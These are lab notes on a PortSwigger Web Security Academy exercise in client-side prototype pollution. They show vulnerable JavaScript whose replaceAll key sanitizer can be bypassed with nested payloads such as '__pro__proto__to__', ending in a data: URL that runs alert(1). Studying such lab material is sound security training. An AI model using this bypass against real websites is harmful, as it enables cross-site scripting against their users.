---
title: "Client-Side Prototype Pollution via Flawed Sanitization | PortSwigger"
description: >-
  Client-Side Prototype Pollution via Flawed Sanitization notes for PortSwigger
  Web Security Academy labs, including exploitation workflow, payload testing,
  Burp Suite validation, and remediation contex
icon: code-branch
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Client-Side Prototype Pollution via Flawed Sanitization

### Client-side Prototype Pollution via Flawed Sanitization

#### (1) Background and General Idea

The application reads the URL settings and then turns them into JavaScript object via `deparam(...)`:

* It builds `config = { params: deparam(...) }`
* Then it uses `config.transport_url` to load a `<script src="...">`

To avoid the pollution prototype, the devs added `sanitizeKey()` which removes the following substrings in the keys:/ `constructor`, `__proto__`, `prototype`.

Problem: this sanitization is just a **replaceAll**. If **cut** the prohibited word into pieces, after replacement it can **reconstruct**.

```javascript
async function logQuery(url, params) {
    try {
        await fetch(url, {method: "post", keepalive: true, body: JSON.stringify(params)});
    } catch(e) {
        console.error("Failed storing query");
    }
}

async function searchLogger() {
    let config = {params: deparam(new URL(location).searchParams.toString())};
    if(config.transport_url) {
        let script = document.createElement('script');
        script.src = config.transport_url;
        document.body.appendChild(script);
    }
    if(config.params && config.params.search) {
        await logQuery('/logger', config.params);
    }
}

function sanitizeKey(key) {
    let badProperties = ['constructor','__proto__','prototype'];
    for(let badProperty of badProperties) {
        key = key.replaceAll(badProperty, '');
    }
    return key;
}

window.addEventListener("load", searchLogger);
```

#### 2) Source: Bypass Filter and Pollute `Object.prototype`

The filter removes `__proto__` If it is present as it is. / It is rebuilt by putting `__proto__` **in the middle** of a larger key, so that, after deletion, the final key becomes exactly `__proto__`.

Payload:

```javascript
?__pro__proto__to__[foo]=bar
```

After sanitization:

* `__pro__proto__to__` → (deletion of `__proto__`) → `__proto__`

So it's like:

* `?__proto__[foo]=bar` -> global prototype pollution

Check in console:

```javascript
console.log({}.foo)
```

<figure><img src="../../.gitbook/assets/image (120).png" alt="" width="520"><figcaption></figcaption></figure>

#### (4) Final Exploit: Trigger `alert()`

`transport_url` is polluted with a `data:` schema that runs JS when the script is loaded:

```javascript
?__pro__proto__to__[transport_url]=data:,alert(1)
```

<figure><img src="../../.gitbook/assets/image (121).png" alt=""><figcaption></figcaption></figure>
